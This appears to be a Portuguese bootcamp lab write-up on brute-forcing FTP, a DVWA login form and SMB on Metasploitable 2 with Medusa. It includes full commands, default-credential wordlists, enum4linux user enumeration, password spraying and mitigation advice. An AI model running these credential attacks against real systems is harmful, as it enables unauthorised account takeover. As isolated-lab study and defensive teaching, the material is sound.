# Testes de Força Bruta com Medusa (Kali Linux + Metasploitable 2)

Repositório com a documentação do desafio do bootcamp de Cibersegurança da DIO. A ideia foi montar um ambiente isolado no VirtualBox e testar ataques de força bruta com o Medusa contra alguns serviços vulneráveis do Metasploitable 2 (FTP, DVWA e SMB), além de anotar como mitigar cada caso.

*Obs: tudo aqui foi testado em laboratório local (rede Host-Only), apenas para estudo.*

## Ambiente

Usei duas VMs no VirtualBox em rede `Host-Only` (`vboxnet0`) para não expor nada fora da máquina:

- **Kali Linux (atacante):** `192.168.56.101`
- **Metasploitable 2 (alvo):** `192.168.56.102`

Antes dos testes, fiz um scan rápido com o Nmap para confirmar as portas abertas:

```bash
nmap -sV -p 21,80,139,445 192.168.56.102
```

Portas encontradas: `21` (FTP/vsftpd), `80` (HTTP/Apache com DVWA) e `139/445` (SMB/Samba).

## Wordlists

Para não demorar nos testes do lab, usei duas listas pequenas:

**users.txt**
```text
root
admin
msfadmin
user
guest
service
postgres
```

**passwords.txt**
```text
123456
password
admin
msfadmin
toor
12345678
qwerty
user
```

## Testes realizados

### 1. FTP (porta 21)

```bash
medusa -h 192.168.56.102 -U users.txt -P passwords.txt -M ftp -t 4 -f
```

O `-t 4` roda 4 threads e o `-f` para assim que acha uma combinação válida para o usuário. Depois validei o login manualmente com:

```bash
ftp 192.168.56.102
```

### 2. Formulário web no DVWA (porta 80)

Com a segurança do DVWA em `Low`, rodei o módulo `web-form` apontando para a rota de brute force:

```bash
medusa -h 192.168.56.102 -u admin -P passwords.txt -M web-form \
  -m FORM:"/dvwa/vulnerabilities/brute/?username=^USER^&password=^PASS^&Login=Login" \
  -m FORM-DATA:"get" \
  -m DENY-SIGNAL:"Username and/or password incorrect."
```

Se a sessão exigir cookie, dá para pegar o `PHPSESSID` no DevTools do navegador e adicionar `-m COOKIE:"security=low; PHPSESSID=SEU_COOKIE"`.

### 3. Enumeração e Password Spraying em SMB (portas 139/445)

Primeiro listei os usuários do Samba:

```bash
enum4linux -U 192.168.56.102
```

Depois fiz password spraying testando uma única senha contra a lista de usuários (isso ajuda a evitar bloqueio de conta):

```bash
medusa -h 192.168.56.102 -U users.txt -p "msfadmin" -M smbnt -t 4
```

Para validar o acesso aos compartilhamentos:

```bash
smbclient -L //192.168.56.102 -U msfadmin
```

## Como mitigar

- **Senhas fortes e MFA:** evitar senhas comuns/curtas e ativar autenticação em dois fatores sempre que o serviço permitir.
- **Rate limit / bloqueio:** usar ferramentas como Fail2Ban no servidor (FTP/SSH/SMB) e limitar tentativas no login web.
- **Protocolos mais seguros:** trocar FTP por SFTP/FTPS, desativar SMBv1 e não deixar SMB exposto fora da rede interna.
- **Proteção web e logs:** colocar CAPTCHA/token anti-CSRF nos formulários e monitorar logs de autenticação (`/var/log/auth.log`, Apache e Samba) para pegar picos de erro.

